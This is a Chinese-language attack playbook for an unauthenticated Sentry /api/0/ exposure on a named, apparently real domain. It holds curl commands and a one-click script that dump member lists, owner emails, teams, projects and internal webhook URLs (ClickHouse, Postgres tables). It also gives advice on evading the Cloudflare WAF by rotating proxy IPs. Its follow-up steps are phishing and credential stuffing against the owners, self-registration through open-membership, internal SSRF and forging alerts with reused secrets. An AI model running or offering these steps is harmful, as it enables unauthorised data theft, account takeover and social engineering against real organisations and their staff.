# Sentry 自建实例 /api/0/ 未授权读取（org / members / projects / teams / sentry-apps）

## 0. 适用与前置
- 目标跑的是 Sentry（self-hosted 或商业 SaaS 白标），API 版本 v0，路径前缀 `/api/0/`。
- 只需要公网可达，**不需要**任何账号、Cookie、Authorization、CSRF token。
- 本环境有两套域名：`sentry-saas-prod.<域>`（主 API + Web）和 `e34xxxx.<域>`（另一条回源/别名）。
  同一组织在两个域名上的放行面**不完全一致**（本例 sentry-apps 只在别名域名上通），两个都要打。

## 1. 指纹与"未认证身份"自证
```bash
curl -sS -m 20 https://sentry-saas-prod.cbfes.com/api/0/
# 200 {"version":"0","auth":null,"user":null}
```
`auth:null` / `user:null` 是 Sentry 自己给的未认证身份标记 —— 拿它当"确属匿名"的第一性证据，比看状态码硬。
正常的 Sentry 会把这个端点重定向到 `/auth/login/`（302）或返回 401/403。

## 2. 判据链（按价值排序）

### 2.1 组织枚举（定 org slug，后面全靠它）
```bash
curl -sS -m 20 https://sentry-saas-prod.cbfes.com/api/0/organizations/
```
回显：HTTP 200，1641B
```json
[{"id":"1","slug":"sentry","dateCreated":"2024-11-19T11:53:48Z",
  "allowMemberInvite":true,"allowSuperuserAccess":true,"hasAuthProvider":false,
  "features":[...,"open-membership",...]}]
```
判据：JSON 数组 + 元素含 `slug`。关注 `open-membership`（任何登录用户可自助入组织）与
`allowSuperuserAccess`（超管可读写所有组织）——它们是后续"注册即入组织"的前提。

### 2.2 成员名录 + 角色（最值钱的一发）
```bash
curl -sS -m 30 "https://sentry-saas-prod.cbfes.com/api/0/organizations/sentry/members/?per_page=100"
```
回显：HTTP 200，105001B，100 条；单条结构：
```json
{"id":"1","email":"<REDACTED_OWNER_1>","orgRole":"owner","role":"owner",
 "pending":false,"dateCreated":"2024-11-19T11:55:16Z"}
```
提取管理员：
```bash
curl -sS "https://<HOST>/api/0/organizations/<ORG>/members/?per_page=100" \
 | python3 -c 'import sys,json；[print(m["id"],m["email"],m.get("orgRole")) for m in json.load(sys.stdin) if m.get("orgRole")=="owner"]'
```
本例命中 4 个 owner（邮箱已脱敏）：`<REDACTED_OWNER_1>`、`<REDACTED_OWNER_2>`、
`<REDACTED_OWNER_3>`、`<REDACTED_OWNER_4>`。
这 4 个邮箱是后面撞 Google/GitLab/后台弱口令、做钓鱼与社工的入口，也是 `open-membership`
自助入组织后要提权的目标。

### 2.3 项目清单（内部服务命名 + 环境分层）
```bash
curl -sS "https://e34rsfds.cbfes.com/api/0/organizations/sentry/projects/"
```
回显：HTTP 200，7628B
```
[(1,internal), (4,lobby-web-next-prod), (5,lobby-web-next-stest),
 (2,lobby-web-next-test),  (3,lobby-web-next-try)]
```
`prod/test/stest/try` 四环境 + `internal` 说明 Sentry 同时给内部服务做监控；
拿到项目 slug 后可以继续试 `/api/0/projects/<org>/<project>/issues/`、`/events/`、`/releases/`
（本例这些路径被 CF WAF 403 挡，见第 4 节）。

### 2.4 团队结构（人员规模、部门划分）
```bash
curl -sS "https://e34rsfds.cbfes.com/api/0/organizations/sentry/teams/"
```
回显：HTTP 200，149101B，84 个团队（`sentry` 27 人、`team-vasti` 25 人，其余为测试团队）。
团队人数 = 该业务线人员规模，可用来判断哪个团队的值班/告警通道值得进一步钓。

### 2.5 Internal Integration 应用（内网坐标 + 库表名）
```bash
curl -sS "https://e34rsfds.cbfes.com/api/0/organizations/sentry/sentry-apps/"
```
回显：HTTP 200，27453B，29 个 internal app。关键字段 `webhookUrl`：
```
http://172.18.0.3:8123/?query=...                                                  # ClickHouse HTTP 接口
postgresql('postgres:5432','postgres','auth_user') / ('django_session')            # Sentry 自身 PG 库表
```
意义：
- `172.18.0.3:8123` = ClickHouse，`?query=` 前缀说明后端会把告警事件写成 SQL 去查 ClickHouse；
  这是内网坐标 + 一条潜在的查询注入面（webhook 由 Sentry 服务端发起 → 天然的服务端请求）。
- `postgres:5432` + `auth_user` / `django_session` = Sentry 自己的用户表与会话表，
  也就是"进后台"的直接目标（Sentry 组织管理员 = 该组织所有监控数据/告警配置的读写权）。
- 29 个 app 里通常还带 `clientSecret` / `verifyInstall` 字段，一并落盘。

## 3. 一键脚本
```bash
#!/usr/bin/env bash
# usage: bash sentry_api0_unauth.sh https://sentry-saas-prod.example.com sentry
set -u
HOST=${1%/}; ORG=${2:-sentry}; OUT=${3:-./sentry_api0_$$
mkdir -p "$OUT"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
get(){ curl -sS -m 30 -A "$UA" -H 'Accept: application/json' -w "\n%{http_code} %{size_download}" "$1"; }

echo "== /api/0/ (未认证自证)";      get "$HOST/api/0/"                    | tee "$OUT/root.txt"
echo "== organizations";            get "$HOST/api/0/organizations/"       > "$OUT/orgs.txt"
echo "== members";                  get "$HOST/api/0/organizations/$ORG/members/?per_page=100" > "$OUT/members.txt"
echo "== teams";                    get "$HOST/api/0/organizations/$ORG/teams/"  > "$OUT/teams.txt"
echo "== projects";                 get "$HOST/api/0/organizations/$ORG/projects/" > "$OUT/projects.txt"
echo "== sentry-apps";              get "$HOST/api/0/organizations/$ORG/sentry-apps/" > "$OUT/apps.txt"
for f in orgs members teams projects apps; do
  printf '%-9s tail=%s\n' "$f" "$(tail -1 "$OUT/$f.txt")"
done
grep -oE '"webhookUrl":"[^"]+' "$OUT/apps.txt" | sort -u
python3 - "$OUT/members.txt" <<'PY'
import json,sys
raw=open(sys.argv[1]).read().rsplit('\n',1)[0]
try: d=json.loads(raw)
except Exception: sys.exit('members 非 JSON（大概被 WAF 挡了）')
print('members:',len(d))
for m in d:
    if m.get('orgRole')=='owner': print('OWNER', m.get('id'), m.get('email'))
PY
```

## 4. 失败态与归因（重要，别误判成"漏洞不存在"）
| 现象 | 含义 | 处置 |
|---|---|---|
| `403` + 4544B HTML（`<!DOCTYPE html>…Just a moment/Attention Required`） | Cloudflare 拦截页，多半是**短时间内请求过多**被限速，或该路径命中 WAF 规则 | 停 1-2 分钟、换出口 IP（代理池 rotate）、降速，再打；别在同一秒连发 10 个 |
| `521 error code: 521` | CF 连不上源站（别名域名回源挂了 / 源站只对主域名活着） | 换另一个域名（主域名 ↔ 别名域名）交叉验证 |
| `200 []` | 端点通但匿名没有 membership，返回空集 | 正常行为，不是漏洞；`/api/0/projects/` 就是这种（200 []） |
| `404` / 521（`/api/0/organizations/zzqq-nonexist-1234/`） | 不存在的 org | **阴性对照**，用来证明服务端不是在"任何路径都放行" |
| `issues/` `events/` `releases/` `members/<id>/` 统一 403(CF WAF) 或 521 | 单体详情/事件面被边缘规则挡 | 别在这类路径上耗；组织级列表面（members/teams/projects/apps）才是这套配置的破口 |
| 302 → `/auth/login/` | 该实例是正常鉴权的 Sentry | 换组织级端点再试一次，仍 302 就收手 |

## 5. 后续可做的动作
1. **open-membership 自助入组织**：组织 `features` 含 `open-membership` 时，走 `/auth/register/`
   建号后访问 `/organizations/<org>/` 通常能直入组织，从只读成员列表变成有身份成员 —— 这是
   "拿到后台入口与有效凭据（或绕过登录）"的最短路径之一。
2. **owner 邮箱回灌**：4 个 owner 邮箱做 Google/GitLab/GitHub 账号存在性探测（`accounts.google.com`
   的 identifier 流程可回显头像/昵称），再配 `open-membership` 入组织后提权。
3. **sentry-apps 内网坐标**：`172.18.0.3:8123`（ClickHouse）与 `postgres:5432` 交给内网 SSRF /
   端口探测去接；`auth_user`/`django_session` 是 Sentry 自身后台库，能拿到 PG 读写即等于后台接管。
4. **`clientSecret` 复用**：internal app 的 secret 若与内部 webhook 校验共用，可伪造 Sentry 告警事件
   打到内部接收端（常是 ClickHouse 查询或告警机器人）。

## 6. 阴性对照（写报告时带上）
```
GET /api/0/                                    → 200 {"version":"0","auth":null,"user":null}   ← 未认证自证
GET /api/0/projects/                           → 200 []                                       ← 匿名无 membership
GET /api/0/organizations/zzqq-nonexist-1234/   → 404/521                                       ← 非"全放行"
GET /api/0/organizations/sentry/members/?per_page=100 → 200 105001B（100 条，4 个 owner）        ← 正证
```